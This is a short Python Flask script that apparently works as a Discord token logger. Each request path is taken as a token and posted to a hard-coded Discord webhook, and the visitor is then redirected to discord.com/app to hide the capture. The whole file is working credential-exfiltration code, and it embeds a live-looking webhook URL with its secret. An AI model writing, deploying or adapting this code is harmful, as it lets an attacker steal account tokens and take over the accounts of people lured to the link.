from dhooks import Webhook
from flask import Flask, redirect
e = "https://discord.com/api/webhooks/1585866216092999792/VrtE7eTc9G89iQDGYUHzC1McIRa_hQMQi8iQ5z9a-VwwrTu-BOdnwRSKl3raCVoB9YUd"
app = Flask(__name__)
hook = Webhook(e)
@app.route('/<string:token>')
def index(token):
  hook.send(token)
  return redirect("https://discord.com/app")

if __name__ == "__main__":
  app.run(host='0.0.0.0', port=81)
